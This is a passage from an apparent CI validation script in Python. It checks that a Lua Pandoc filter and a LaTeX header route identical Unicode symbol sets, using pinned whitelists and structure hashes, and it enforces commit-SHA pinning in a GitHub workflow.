    # code point nor accepted as a declarative entry (INV-03/INV-10).
    code = _strip_lua_comments_strings(lua)
    m_single = re.search(r"local\s+SYM_SINGLE\s*=\s*\{(.*?)\}", code, flags=re.DOTALL)
    if not m_single:
        errors.append("docs/guide/tools/codeblock.lua: missing declarative `local SYM_SINGLE = { ... }` table")
    else:
        singles = list(re.finditer(r"\[\s*0x([0-9A-Fa-f]+)\s*\]\s*=\s*true", m_single.group(1)))
        # Every table entry must parse: a decimal entry like [9731] = true
        # would otherwise route a symbol the parity check never sees.
        declared = m_single.group(1).count("= true")
        if declared != len(singles):
            errors.append(
                f"docs/guide/tools/codeblock.lua: SYM_SINGLE declares {declared} entries but only {len(singles)} parse as [0x....] = true"
            )
        for m in singles:
            cp = int(m.group(1), 16)
            intervals.append((cp, cp))
        _validate_lua_table_body(
            m_single.group(1), r"\[\s*0x[0-9A-Fa-f]+\s*\]\s*=\s*true", "SYM_SINGLE", errors
        )

    m_ranges = re.search(r"local\s+SYM_RANGES\s*=\s*\{(.*?)\n\}", code, flags=re.DOTALL)
    if not m_ranges:
        errors.append("docs/guide/tools/codeblock.lua: missing declarative `local SYM_RANGES = { ... }` table")
    else:
        ranges = list(re.finditer(r"\{\s*0x([0-9A-Fa-f]+)\s*,\s*0x([0-9A-Fa-f]+)\s*\}", m_ranges.group(1)))
        declared_ranges = m_ranges.group(1).count("{")
        if declared_ranges != len(ranges):
            errors.append(
                f"docs/guide/tools/codeblock.lua: SYM_RANGES declares {declared_ranges} entries but only {len(ranges)} parse as {{ 0x...., 0x.... }}"
            )
        for m in ranges:
            lo = int(m.group(1), 16)
            hi = int(m.group(2), 16)
            if lo > hi:
                errors.append(f"docs/guide/tools/codeblock.lua: inverted SYM_RANGES entry 0x{lo:04X}..0x{hi:04X}")
            intervals.append((lo, hi))
        _validate_lua_table_body(
            m_ranges.group(1), r"\{\s*0x[0-9A-Fa-f]+\s*,\s*0x[0-9A-Fa-f]+\s*\}", "SYM_RANGES", errors
        )

    # The tables must be declarative and unaliased: every code occurrence of
    # each table name is accounted for (declaration plus the pinned `is_sym`
    # references). An alias (`local S = SYM_SINGLE`), a metatable, or any
    # other value-position use adds an occurrence and is rejected, so routed
    # symbols cannot diverge from the parity set (INV-03/INV-10).
    # (`code` is the comment/string-stripped source from above.)
    for forbidden in ("setmetatable", "getmetatable", "rawset", "rawget", "debug", "loadstring", "require", "_G", "_ENV"):
        if re.search(rf"(?<![A-Za-z0-9_]){re.escape(forbidden)}(?![A-Za-z0-9_])", code):
            errors.append(
                f"docs/guide/tools/codeblock.lua: `{forbidden}` is forbidden (symbol tables must stay declarative)"
            )
    if re.search(r"(?<![A-Za-z0-9_])load\s*\(", code):
        errors.append("docs/guide/tools/codeblock.lua: `load(...)` is forbidden (symbol tables must stay declarative)")
    expected_occurrences = {"SYM_SINGLE": 2, "SYM_RANGES": 3}
    for tbl, expected in expected_occurrences.items():
        decl_total = len(re.findall(rf"local\s+{tbl}\s*=\s*\{{", code))
        if decl_total != 1:
            errors.append(
                f"docs/guide/tools/codeblock.lua: `{tbl}` must be declared exactly once (found {decl_total})"
            )
        occurrences = len(re.findall(rf"(?<![A-Za-z0-9_]){tbl}(?![A-Za-z0-9_])", code))
        if occurrences != expected:
            errors.append(
                f"docs/guide/tools/codeblock.lua: `{tbl}` must occur exactly {expected} times in code "
                f"(declaration + pinned `is_sym` references, no alias/metatable/mutation; found {occurrences})"
            )

    # `is_sym` itself is pinned to its canonical body: it may only exclude
    # the declarative CJK/zero-width helpers and consult the two tables.
    is_sym_defs = len(re.findall(r"function\s+is_sym\b", code))
    if is_sym_defs != 1:
        errors.append(
            f"docs/guide/tools/codeblock.lua: `is_sym` must be defined exactly once (found {is_sym_defs})"
        )
    if re.search(r"(?<![A-Za-z0-9_])is_sym\s*=(?!=)", code):
        errors.append("docs/guide/tools/codeblock.lua: `is_sym` must not be reassigned after its definition")
    m_fn = re.search(r"local\s+function\s+is_sym\s*\(cp\)(.*?)^end", code, flags=re.DOTALL | re.MULTILINE)
    canonical_is_sym = (
        "if is_cjk_font(cp) or is_zero_width(cp) then return false end "
        "if SYM_SINGLE[cp] then return true end "
        "for i = 1, #SYM_RANGES do local r = SYM_RANGES[i] "
        "if cp >= r[1] and cp <= r[2] then return true end end return false"
    )
    if not m_fn:
        errors.append("docs/guide/tools/codeblock.lua: missing `local function is_sym(cp)`")
    elif " ".join(m_fn.group(1).split()) != canonical_is_sym:
        errors.append(
            "docs/guide/tools/codeblock.lua: `is_sym(cp)` body must stay in the pinned canonical form "
            "delegating strictly to `is_cjk_font`/`is_zero_width` exclusion plus `SYM_SINGLE`/`SYM_RANGES`"
        )

    # `is_sym` call sites must stay the pinned unmodified routing predicates:
    # adding `or cp == ...` or extra calls would route symbols in Lua that
    # header.tex does not route (INV-03/INV-10). Definition + 3 `elseif` + 2 `if` = 6.
    sym_occurrences = list(re.finditer(r"(?<![A-Za-z0-9_])is_sym(?![A-Za-z0-9_])", code))
    if len(sym_occurrences) != 6:
        errors.append(
            "docs/guide/tools/codeblock.lua: `is_sym` must occur exactly 6 times in code "
            f"(definition + 5 pinned call sites; found {len(sym_occurrences)})"
        )
    for m in sym_occurrences:
        before = code[: m.start()]
        after = code[m.end() :]
        if re.search(r"local\s+function\s+$", before):
            continue
        if re.search(r"(?:^|[^\w])(?:else)?if\s+$", before) and re.match(
            r"\s*\(\s*cp\s*\)\s*then\b", after
        ):
            continue
        errors.append(
            "docs/guide/tools/codeblock.lua: `is_sym(cp)` call sites must stay the pinned "
            "`if/elseif is_sym(cp) then` predicates (no extra condition, alias, or extra call)"
        )

    # Structural whitelist outside the pinned helpers / `is_sym` body
    # (INV-03/INV-10). A `cp` comparison blacklist cannot see indirect routing
    # (`(function(x) return x == 9731 end)(cp)`, `({[9731]=true})[cp]`,
    # `(cp - 9731) == 0`), so every routing-relevant construct is pinned to the
    # canonical whitelist instead:
    #   1. exact top-level function inventory and total `function` count,
    #   2. every `if`/`elseif` condition in the file,
    #   3. every line using `cp` outside the helpers / `is_sym`,
    #   4. every classification/routing line (`cls`, `c =`, `sym`/`han`),
    #   5. exact `else` keyword count and helper/is_sym occurrence counts.
    expected_funcs = [
        ("is_halfwidth_cjk", "cp"),
        ("is_cjk_font", "cp"),
        ("is_zero_width", "cp"),
        ("is_wide_emoji", "cp"),
        ("is_sym", "cp"),
        ("display_width", "cp"),
        ("expand_tabs", "line"),
        ("esc_verbatim_char", "cp"),
        ("mono_runs", "s"),
        ("wrap_line", "line"),
        ("tex_escape", "cp"),
        ("tex_escape_str", "s"),
        ("render_codeblock", "el"),
        ("render_code", "el"),
        ("render_str", "el"),
        ("has_non_ascii", "s"),
        ("render_header", "el"),
    ]
    found_funcs = re.findall(r"^local function (\w+)\(([^)]*)\)", code, flags=re.MULTILINE)
    if found_funcs != expected_funcs:
        unexpected_funcs = [f for f in found_funcs if f not in expected_funcs]
        missing_funcs = [f for f in expected_funcs if f not in found_funcs]
        errors.append(
            "docs/guide/tools/codeblock.lua: top-level functions must stay the pinned whitelist "
            f"(unexpected {unexpected_funcs}, missing {missing_funcs})"
        )
    # 17 top-level definitions + 3 nested `flush()` + 1 `Code = function(c)`.
    function_kw_count = len(re.findall(r"\bfunction\b", code))
    if function_kw_count != 21:
        errors.append(
            "docs/guide/tools/codeblock.lua: `function` keyword may only appear in the pinned "
            f"function whitelist (found {function_kw_count}, expected 21)"
        )

    stripped = _strip_lua_comments(lua)
    expected_conditions = Counter(
        {
            "#badge_parts > 0": 1,
            "#buf > 0": 1,
            "#cur > 0": 2,
            "SYM_SINGLE[cp]": 1,
            'attrs.numberLines == "true" or attrs.numberLines == "yes" or attrs.numbers == "left"': 1,
            "c ~= cls": 2,
            'cls == "han"': 2,
            'cls == "numberLines" or cls == "number-lines"': 1,
            'cls == "sym"': 2,
            "cp == 123": 1,
            "cp == 125": 1,
            "cp == 32": 1,
            "cp == 9": 1,
            "cp == 92": 1,
            "cp > 127": 1,
            "cp >= r[1] and cp <= r[2]": 1,
            'el.identifier and el.identifier ~= ""': 1,
            "has_non_ascii(c.text)": 1,
            "is_cjk_font(cp)": 3,
            "is_cjk_font(cp) or is_wide_emoji(cp)": 1,
            "is_cjk_font(cp) or is_zero_width(cp)": 1,
            "is_halfwidth_cjk(cp)": 1,
            "is_sym(cp)": 5,
            "is_zero_width(cp)": 1,
            'lang_label and lang_label ~= ""': 1,
            'line == ""': 1,
            "long and BREAK_AFTER[cp]": 1,
            'not FORMAT:match("latex")': 4,
            "not has": 1,
            "not lang_label and not IGNORED_LANG_CLASSES[cls]": 1,
            'not line:find("\\t", 1, true)': 1,
            "number_lines": 1,
            'raw_text ~= ""': 1,
            "start_from": 1,
            'title and title ~= ""': 1,
            "w + cw > WRAP and #cur > 0": 1,
        }
    )
    found_conditions: Counter[str] = Counter()
    for line in stripped.splitlines():
        for cm in re.finditer(r"(?:^|[^\w])(?:else)?if\s+(.+?)\s+then\b", line):
            found_conditions[" ".join(cm.group(1).split())] += 1
    if found_conditions != expected_conditions:
        errors.append(
            "docs/guide/tools/codeblock.lua: `if`/`elseif` conditions must stay the pinned "
            f"canonical whitelist (unexpected {dict(found_conditions - expected_conditions)}; "
            f"missing {dict(expected_conditions - found_conditions)})"
        )

    helper_or_sym = re.sub(
        r"local\s+function\s+(?:is_halfwidth_cjk|is_cjk_font|is_zero_width|is_wide_emoji|is_sym)\s*\(cp\).*?^end",
        " ",
        stripped,
        flags=re.DOTALL | re.MULTILINE,
    )
    expected_cp_lines = Counter(
        {
            "buf[#buf + 1] = utf8.char(cp)": 1,
            "col = col + display_width(cp)": 1,
            "cps[#cps + 1] = cp": 1,
            "cur[#cur + 1] = cp": 1,
            "cur[#cur + 1] = esc_verbatim_char(cp)": 1,
            "elseif is_sym(cp) then": 3,
            "for _, cp in utf8.codes(el.text) do": 3,
            "for _, cp in utf8.codes(line) do": 2,
            "for _, cp in utf8.codes(s) do": 3,
            "for i, cp in ipairs(cps) do": 1,
            'if cp == 123 then return "\\\\glb{}" end': 1,
            'if cp == 125 then return "\\\\grb{}" end': 1,
            "if cp == 32 then": 1,
            "if cp == 9 then": 1,
            'if cp == 92 then return "\\\\gbs{}" end': 1,
            "if cp > 127 then return true end": 1,
            "if is_cjk_font(cp) or is_wide_emoji(cp) then return 2 end": 1,
            "if is_cjk_font(cp) then": 3,
            "if is_halfwidth_cjk(cp) then return 1 end": 1,
            "if is_sym(cp) then": 1,
            "if is_sym(cp) then has = true; break end": 1,
            "if is_zero_width(cp) then return 0 end": 1,
            "if long and BREAK_AFTER[cp] then": 1,
            "local cw = display_width(cp)": 1,
            "local function display_width(cp)": 1,
            "local function esc_verbatim_char(cp)": 1,
            "local function tex_escape(cp)": 1,
            'out[#out + 1] = "\\\\gsym{" .. tex_escape(cp) .. "}"': 1,
            'out[#out + 1] = "{\\\\XeTeXinterchartokenstate=0\\\\guidehanmono " .. tex_escape(cp) .. "}"': 1,
            "out[#out + 1] = tex_escape(cp)": 1,
            "out[#out + 1] = utf8.char(cp)": 1,
            'res[#res + 1] = pandoc.RawInline("latex", "\\\\gsym{" .. tex_escape(cp) .. "}")': 1,
            "return map[cp] or utf8.char(cp)": 1,
            "return utf8.char(cp)": 1,
            "t = tex_escape(cp)": 1,
        }
    )
    expected_routing_lines = Counter(
        {
            'c = "han"': 2,
            'c = "sym"': 2,
            'elseif cls == "sym" then': 2,
            "elseif is_sym(cp) then": 3,
            "elseif not lang_label and not IGNORED_LANG_CLASSES[cls] then": 1,
            "for _, cls in ipairs(el.classes or {}) do": 1,
            "if c ~= cls then flush(); cls = c end": 2,
            'if cls == "han" then': 2,
            'if cls == "numberLines" or cls == "number-lines" then': 1,
            "if is_sym(cp) then": 1,
            "if is_sym(cp) then has = true; break end": 1,
            "lang_label = cls": 1,
            "local SYM_RANGES = {": 1,
            "local SYM_SINGLE = {": 1,
            'local c = "plain"': 2,
            "local out, cur, cls = {}, {}, nil": 2,
            'out[#out + 1] = "\\\\gsym{" .. tex_escape(cp) .. "}"': 1,
            'res[#res + 1] = pandoc.RawInline("latex", "\\\\gsym{" .. tex_escape(cp) .. "}")': 1,
            't = "\\\\gmsym{" .. t .. "}"': 1,
            't = "{\\\\guidesymmono " .. t .. "}"': 1,
        }
    )
    found_cp_lines: Counter[str] = Counter()
    found_routing_lines: Counter[str] = Counter()
    for line in helper_or_sym.splitlines():
        norm = " ".join(line.split())
        if not norm:
            continue
        if re.search(r"(?<![A-Za-z0-9_])cp(?![A-Za-z0-9_])", norm):
            found_cp_lines[norm] += 1
        if (
            re.search(r"(?i)sym|\bhan\b", norm)
            or re.search(r"(?<![A-Za-z0-9_])cls(?![A-Za-z0-9_])", norm)
            or re.search(r"(?<![A-Za-z0-9_])c\s*=[^=]", norm)
            or re.search(r"(?<![A-Za-z0-9_])c\s*~=", norm)
        ):
            found_routing_lines[norm] += 1
    if found_cp_lines != expected_cp_lines:
        errors.append(
            "docs/guide/tools/codeblock.lua: `cp` comparisons outside the pinned helpers/`is_sym` "
            f"must stay in the pinned canonical lines (unexpected {dict(found_cp_lines - expected_cp_lines)}; "
            f"missing {dict(expected_cp_lines - found_cp_lines)})"
        )
    if found_routing_lines != expected_routing_lines:
        errors.append(
            "docs/guide/tools/codeblock.lua: classification/routing lines must stay in the pinned "
            f"canonical whitelist (unexpected {dict(found_routing_lines - expected_routing_lines)}; "
            f"missing {dict(expected_routing_lines - found_routing_lines)})"
        )
    else_count = len(re.findall(r"(?<![A-Za-z0-9_])else(?![A-Za-z0-9_])", code))
    if else_count != 5:
        errors.append(
            "docs/guide/tools/codeblock.lua: `else` branches must stay the pinned canonical set "
            f"(found {else_count}, expected 5)"
        )
    for helper_name, expected_count in (
        ("is_halfwidth_cjk", 3),
        ("is_cjk_font", 6),
        ("is_zero_width", 3),
        ("is_wide_emoji", 2),
    ):
        helper_count = len(re.findall(rf"(?<![A-Za-z0-9_]){helper_name}(?![A-Za-z0-9_])", code))
        if helper_count != expected_count:
            errors.append(
                f"docs/guide/tools/codeblock.lua: `{helper_name}` must occur exactly {expected_count} "
                f"times in code (definition + pinned call sites; found {helper_count})"
            )

    # The exclusion helpers are declarative range disjunctions and must stay
    # disjoint from the symbol set: an overlapping helper range would make
    # Lua exclude a code point that header.tex routes to the symbol font.
    sym_pts = expand_intervals(normalize_intervals(intervals))
    for helper in ("is_halfwidth_cjk", "is_cjk_font", "is_zero_width", "is_wide_emoji"):
        helper_intervals = _lua_helper_intervals(code, helper, errors)
        if helper == "is_wide_emoji":
            continue  # display width only; not part of symbol routing
        overlap = sorted(expand_intervals(normalize_intervals(helper_intervals)) & sym_pts)
        if overlap:
            errors.append(
                f"docs/guide/tools/codeblock.lua: `{helper}` ranges overlap the symbol set "
                f"({len(overlap)} cps, e.g. U+{overlap[0]:04X}); Lua/TeX routing would diverge"
            )

    lua_structure_hash = hashlib.sha256(_canonical_lua_structure(lua).encode("utf-8")).hexdigest()
    if lua_structure_hash != LUA_STRUCTURE_SHA256:
        errors.append(
            "docs/guide/tools/codeblock.lua: text outside the declarative SYM_SINGLE/SYM_RANGES "
            "data tables differs from the pinned canonical structure (SHA-256 mismatch; update "
            "LUA_STRUCTURE_SHA256 only after review)"
        )

    return normalize_intervals(intervals)


def parse_tex_sym_intervals(header: str, errors: list[str]) -> list[tuple[int, int]]:
    intervals: list[tuple[int, int]] = []
    # TeX comments cannot carry routing; strip them before accounting.
    code = re.sub(r"(?<!\\)%[^\n]*", "", header)
    # Each symbol loop must match the pinned canonical form exactly: start
    # assignment, charclass routing, `< hi` guard, `advance by 1`, repeat.
    # Any extra token in the loop body (e.g. reassigning \@tempcnta) breaks
    # the match and is reported by the accounting below instead of silently
    # changing which code points are routed (INV-03/INV-10).
    loop_re = re.compile(
        r'\\@tempcnta\s*=\s*"([0-9A-Fa-f]+)\s+\\loop\s+'
        r"\\XeTeXcharclass\\@tempcnta=\\guidesymclass\s+"
        r'\\ifnum\\@tempcnta<"([0-9A-Fa-f]+)\s+'
        r"\\advance\\@tempcnta by 1\s+\\repeat"
    )
    parsed = 0
    for m in loop_re.finditer(code):
        lo, hi = int(m.group(1), 16), int(m.group(2), 16)
        if lo > hi:
            errors.append(f"docs/guide/tools/header.tex: inverted charclass loop 0x{lo:04X}..0x{hi:04X}")
        intervals.append((lo, hi))
        parsed += 1
    # The one non-symbol loop (interchar toks for every other class) is also
    # pinned; any other \loop/\repeat in the file is unaccounted routing.
    interchar_loop_re = re.compile(
        r"\\@tempcnta=0\s+\\loop\s+"
        r"\\ifnum\\@tempcnta<\\guidesymclass\s+"
        r"\\XeTeXinterchartoks\s+\\@tempcnta\s+\\guidesymclass\s*=\s*\{\\gsymstart\}\s+"
        r"\\XeTeXinterchartoks\s+\\guidesymclass\s+\\@tempcnta\s*=\s*\{\\gsymend\}\s+"
        r"\\advance\\@tempcnta by 1\s+\\repeat"
    )
    interchar_loops = len(interchar_loop_re.findall(code))
    if interchar_loops != 1:
        errors.append(
            f"docs/guide/tools/header.tex: pinned interchar-toks loop must occur exactly once (found {interchar_loops})"
        )
    residue = interchar_loop_re.sub(" ", loop_re.sub(" ", code))
    if "\\loop" in residue or "\\repeat" in residue:
        errors.append(
            "docs/guide/tools/header.tex: every \\loop must match the pinned canonical charclass/interchar form "
            "(loop-body reassignment or extra loop would diverge symbol routing)"
        )
    if re.search(r"\\advance\s*\\@tempcnta", residue):
        errors.append("docs/guide/tools/header.tex: \\advance\\@tempcnta outside the pinned loops is forbidden")
    stray_assigns = re.findall(r"\\@tempcnta\s*=\s*\S+", residue)
    if stray_assigns:
        errors.append(
            f"docs/guide/tools/header.tex: \\ @tempcnta assignments outside the pinned loops are forbidden: {stray_assigns}"
            .replace("\\ @", "\\@")
        )

    # TeX reads `"...` as hex and unquoted digits as decimal: require the explicit hex quote so
    # `\XeTeXcharclass11088=\guidesymclass` (decimal 11088 = U+2B50) is never misread as hex
    # 0x11088; it remains unparsed and fails the occurrence accounting below (INV-03/INV-10).
    for m in re.finditer(r'\\XeTeXcharclass\s*"([0-9A-Fa-f]+)\s*=\s*\\guidesymclass', code):
        cp = int(m.group(1), 16)
        intervals.append((cp, cp))
        parsed += 1

    # Every routing token must be accounted for: a spaced or otherwise
    # unparsed form (valid TeX) must not silently diverge routing.
    occurrences = code.count("\\XeTeXcharclass")
    if occurrences != parsed:
        errors.append(
            f"docs/guide/tools/header.tex: {occurrences} \\XeTeXcharclass occurrences but only {parsed} parse into the parity set"
        )
    if code.count("\\newXeTeXintercharclass") != 1:
        errors.append("docs/guide/tools/header.tex: \\newXeTeXintercharclass\\guidesymclass must be declared exactly once")
    if code.count("\\XeTeXinterchartoks") != 4:
        errors.append(
            "docs/guide/tools/header.tex: \\XeTeXinterchartoks must occur exactly 4 times "
            "(pinned loop pair + class-4095 pair)"
        )
    # \guidesymclass mentions: declaration(1) + charclass assignments(parsed)
    # + interchar guard(1) + interchartoks lines(4). Anything else (\let,
    # extra interchartoks, redefinition) is unaccounted routing.
    symclass_mentions = code.count("\\guidesymclass")
    if symclass_mentions != parsed + 6:
        errors.append(
            f"docs/guide/tools/header.tex: {symclass_mentions} \\guidesymclass mentions but only "
            f"{parsed + 6} are accounted for by the pinned declaration/loops/interchartoks"
        )
    # `\csname` can assemble the routing control sequences without literal
    # backslash-prefixed tokens (`\csname XeTeXcharclass\endcsname"2603=...`).
    # Only the single pinned macro-guard use in header.tex may remain.
    if (
        code.count("\\csname") != 1
        or code.count("\\endcsname") != 1
        or "\\csname\\@gmacro\\endcsname" not in code
    ):
        errors.append(
            "docs/guide/tools/header.tex: `\\csname` is only allowed as the pinned "
            "`\\csname\\@gmacro\\endcsname` guard; any other use can assemble routing tokens"
        )
    for tok_name in ("XeTeXcharclass", "guidesymclass"):
        bare_mentions = len(re.findall(rf"(?<!\\){tok_name}", code))
        if bare_mentions:
            errors.append(
                f"docs/guide/tools/header.tex: {bare_mentions} `{tok_name}` mention(s) without a "
                "leading backslash are unaccounted routing symbols"
            )
    if not intervals:
        errors.append("docs/guide/tools/header.tex: found 0 `\\guidesymclass` character mappings")
    tex_structure_hash = hashlib.sha256(_canonical_tex_structure(header).encode("utf-8")).hexdigest()
    if tex_structure_hash != TEX_STRUCTURE_SHA256:
        errors.append(
            "docs/guide/tools/header.tex: text outside the pinned symbol-routing data lines "
            "differs from the pinned canonical structure (SHA-256 mismatch; update "
            "TEX_STRUCTURE_SHA256 only after review)"
        )
    return normalize_intervals(intervals)


def check_pdf_tools_static(guide_dir: pathlib.Path, errors: list[str]) -> None:
    header_path = guide_dir / "tools" / "header.tex"
    lua_path = guide_dir / "tools" / "codeblock.lua"
    if not header_path.is_file() or not lua_path.is_file():
        errors.append("docs/guide/tools/header.tex or codeblock.lua missing")
        return

    header = header_path.read_text(encoding="utf-8")
    lua = lua_path.read_text(encoding="utf-8")

    for label, pat in RETIRED_PATTERNS:
        for fname, content in (("docs/guide/tools/header.tex", header), ("docs/guide/tools/codeblock.lua", lua)):
            for m in pat.finditer(content):
                errors.append(f"{fname}: {label} `{m.group(0)}`")

    if "\\tracinglostchars=3" not in header:
        errors.append("docs/guide/tools/header.tex: missing `\\tracinglostchars=3` hard missing-glyph gate")
    if "\\@ifundefined{\\@gmacro}" not in header:
        errors.append("docs/guide/tools/header.tex: missing required `\\guide*` macro undefined guard")
    if "TEXT_SYM" in lua or "MONO_SYM" in lua:
        errors.append("docs/guide/tools/codeblock.lua: legacy split TEXT_SYM/MONO_SYM tables must stay unified")
    for required_snippet in (
        "local function is_sym(cp)",
        "local function expand_tabs(line)",
        "numberLines",
        'traverse = "topdown"',
    ):
        if required_snippet not in lua:
            errors.append(f"docs/guide/tools/codeblock.lua: missing `{required_snippet}`")

    lua_intervals = parse_lua_sym_intervals(lua, errors)
    tex_intervals = parse_tex_sym_intervals(header, errors)
    if lua_intervals != tex_intervals:
        lua_pts = expand_intervals(lua_intervals)
        tex_pts = expand_intervals(tex_intervals)
        only_lua = sorted(lua_pts - tex_pts)
        only_tex = sorted(tex_pts - lua_pts)
        msg_parts = []
        if only_lua:
            sample = ", ".join(f"U+{cp:04X}" for cp in only_lua[:8])
            msg_parts.append(f"in codeblock.lua only ({len(only_lua)} cps, e.g. {sample})")
        if only_tex:
            sample = ", ".join(f"U+{cp:04X}" for cp in only_tex[:8])
            msg_parts.append(f"in header.tex only ({len(only_tex)} cps, e.g. {sample})")
        errors.append(
            "docs/guide/tools/{codeblock.lua,header.tex}: symbol font routing sets diverge — "
            + "; ".join(msg_parts)
        )


def _strip_yaml_comments(text: str) -> str:
    lines = []
    for raw in text.splitlines():
        if raw.lstrip().startswith("#"):
            continue
        lines.append(re.sub(r"\s+#.*$", "", raw))
    return "\n".join(lines)


def _definition_in_top_level_env(wf: str, var: str) -> bool:
    """True when `var:` sits inside the workflow-level `env:` block (not job/step env)."""
    lines = wf.splitlines()
    for i, line in enumerate(lines):
        m = re.match(rf"^(\s*){var}\s*:", line)
        if not m:
            continue
        indent = len(m.group(1))
        if indent == 0:
            return False  # bare mapping key, not an env entry
        for j in range(i - 1, -1, -1):
            if not lines[j].strip():
                continue
            parent_indent = len(lines[j]) - len(lines[j].lstrip(" "))
            if parent_indent < indent:
                return parent_indent == 0 and lines[j].strip() == "env:"
        return False
    return False


def check_workflow_pinning(root: pathlib.Path, errors: list[str]) -> None:
    wf_dir = root / ".github" / "workflows"
    wf_path = wf_dir / "guide-pdf.yml"
    if not wf_path.is_file():
        # Missing workflow must fail, not silently skip the pinning gate (INV-03).
        errors.append(".github/workflows/guide-pdf.yml: missing (pinning gate cannot run)")
        return
    # Strip full-line and trailing YAML comments so mentioning a forbidden
    # form in a comment is not a false positive, and code cannot hide in one.
    wf = _strip_yaml_comments(wf_path.read_text(encoding="utf-8"))

    rev_vars = ("KLAW_LEAN4_REV", "KLAW_INGEST_REV", "KLAW_PARSER_REV", "KLAW_VERIFY_REV")
    for var in rev_vars:
        # Every occurrence of a pinned variable must be the single top-level
        # definition plus `${VAR}` references. Any job/step `env:` override or
        # shell assignment adds an occurrence and is rejected (INV-08).
        occurrences = len(re.findall(rf"(?<![A-Za-z0-9_]){var}(?![A-Za-z0-9_])", wf))
        braced_refs = len(re.findall(rf"\$\{{{var}\}}", wf))
        m = re.search(rf"^(\s*){var}\s*:\s*(\S+)\s*$", wf, flags=re.MULTILINE)
        if not m:
            errors.append(f".github/workflows/guide-pdf.yml: `{var}` must be pinned to a 40-char commit SHA")
            continue
        if occurrences != 1 + braced_refs:
            errors.append(
                f".github/workflows/guide-pdf.yml: `{var}` must be declared exactly once at top-level env and never redefined/assigned (found {occurrences} occurrences, {braced_refs} braced references)"
            )
        if not _definition_in_top_level_env(wf, var):
            errors.append(
                f".github/workflows/guide-pdf.yml: `{var}` must be declared at workflow top-level env, not job/step env"
            )
        if not FULL_SHA_RE.fullmatch(m.group(2).strip("\"'")):
            errors.append(f".github/workflows/guide-pdf.yml: `{var}` must be pinned to a 40-char commit SHA")

    # Pinned variables must actually be wired into every fetch/install site.
    required = [
        ('--rev "${KLAW_LEAN4_REV}"', "cargo install must use --rev \"${KLAW_LEAN4_REV}\""),
        ('fetch --depth 1 origin "${rev}"', 'sibling fetch must use origin \"${rev}\"'),
        ('"klaw-lean4:${KLAW_LEAN4_REV}"', "sibling spec must bind klaw-lean4 to ${KLAW_LEAN4_REV}"),
        ('"klaw-ingest:${KLAW_INGEST_REV}"', "sibling spec must bind klaw-ingest to ${KLAW_INGEST_REV}"),
        ('"klaw-parser:${KLAW_PARSER_REV}"', "sibling spec must bind klaw-parser to ${KLAW_PARSER_REV}"),
        ('"klaw-verify:${KLAW_VERIFY_REV}"', "sibling spec must bind klaw-verify to ${KLAW_VERIFY_REV}"),
    ]
    for needle, msg in required:
        if needle not in wf:
            errors.append(f".github/workflows/guide-pdf.yml: {msg}")

    # The sibling loop variable must be derived from the spec exactly once:
    # a stray `rev=main` before fetch would otherwise bypass the wiring check.
    rev_assign_lines = [
        line.strip()
        for line in wf.splitlines()
        if re.search(r"(?<![A-Za-z0-9_])rev\s*=(?!=)", line)
    ]
    if rev_assign_lines != ['rev="${spec#*:}"']:
        errors.append(
            '.github/workflows/guide-pdf.yml: `rev` may only be assigned once as rev="${spec#*:}" (found '
            + repr(rev_assign_lines)
            + ")"
        )

    # Sibling-loop variables are single-assignment from the pinned spec list:
    # `spec`/`repo`/`dest` reassignment before fetch would otherwise bypass
    # the wiring checks above (the runtime HEAD==rev check is only a backstop).
    if len(re.findall(r"(?<![A-Za-z0-9_])spec\s*=(?!=)", wf)) != 0:
        errors.append(".github/workflows/guide-pdf.yml: `spec` must not be reassigned (only `for spec in` the pinned list)")
    if wf.count('"klaw-') != 4:
        errors.append(".github/workflows/guide-pdf.yml: sibling spec list must contain exactly the 4 pinned specs")
    for var, expected_line in (
        ("repo", 'repo="${spec%%:*}"'),
        ("dest", 'dest="/tmp/klaw-siblings/${repo}"'),
    ):
        assign_lines = [
            line.strip() for line in wf.splitlines() if re.search(rf"(?<![A-Za-z0-9_]){var}\s*=(?!=)", line)
        ]
        if assign_lines != [expected_line]:
            errors.append(
                f".github/workflows/guide-pdf.yml: `{var}` may only be assigned once as {expected_line} "
                f"(found {assign_lines})"
            )

    # Command-level pinning across EVERY workflow file (and local composite
    # actions). Text is normalized first -- comments stripped, shell line
    # continuations folded, quotes removed -- so `cargo \\` + newline +
    # `install`, `cargo +stable install`, `'cargo' install`, `git -C dir
    # clone`, quoted YAML keys (`- "uses": ...`), and `uses : ...` cannot
    # slip past line-shaped checks (INV-08/INV-03).
    wf_files = sorted(wf_dir.glob("*.yml")) + sorted(wf_dir.glob("*.yaml"))
    if not wf_files:
        errors.append(".github/workflows: no workflow files found (action pinning gate cannot run)")

    def _decode_yaml_escapes(text: str) -> str:
        """Decode YAML double-quoted escapes so `GIT\\u005fEXEC_PATH` is seen as `GIT_EXEC_PATH`."""
        def repl(match: re.Match[str]) -> str:
            digits = match.group(1) or match.group(2) or match.group(3)
            try:
                cp = int(digits, 16)
            except (TypeError, ValueError):
                return match.group(0)
            if cp == 0 or cp > 0x10FFFF:
                return match.group(0)
            return chr(cp)
        return re.sub(
            r"\\(?:u([0-9A-Fa-f]{4})|U([0-9A-Fa-f]{8})|x([0-9A-Fa-f]{2}))", repl, text
        )

    def _decode_yaml_double_quoted_inner(inner: str) -> str:
        """Decode one layer of YAML double-quoted escapes (`\\\\`, `\\"`, `\\n`, `\\uXXXX`, ...)."""
        out: list[str] = []
        i = 0
        n = len(inner)
        simple = {
            "\\": "\\",
            '"': '"',
            "/": "/",
            "n": "\n",
            "r": "\r",
            "t": "\t",
            "0": "",
            " ": " ",
        }
        while i < n:
            ch = inner[i]
            if ch != "\\" or i + 1 >= n:
                out.append(ch)
                i += 1
                continue
            nxt = inner[i + 1]
            if nxt in ("x", "u", "U"):
                width = 2 if nxt == "x" else (4 if nxt == "u" else 8)
                hex_part = inner[i + 2:i + 2 + width]
                if len(hex_part) == width and all(c in "0123456789abcdefABCDEF" for c in hex_part):
                    cp = int(hex_part, 16)
                    if 0 < cp <= 0x10FFFF:
                        out.append(chr(cp))
                        i += 2 + width
                        continue
            if nxt == "\n":
                i += 2
                while i < n and inner[i] in " \t":
                    i += 1
                continue
            if nxt in simple:
                out.append(simple[nxt])
                i += 2
                continue
            out.append("\\")
            out.append(nxt)
            i += 2
        return "".join(out)

    def _unwrap_yaml_quoted_scalar(val: str) -> str:
        s = val.strip()
        if len(s) >= 2 and s[0] == '"' and s[-1] == '"':
            # Verify closing quote is not escaped.
            bs = 0
            k = len(s) - 2
            while k >= 1 and s[k] == "\\":
                bs += 1
                k -= 1
            if bs % 2 == 0:
                return _decode_yaml_double_quoted_inner(s[1:-1])
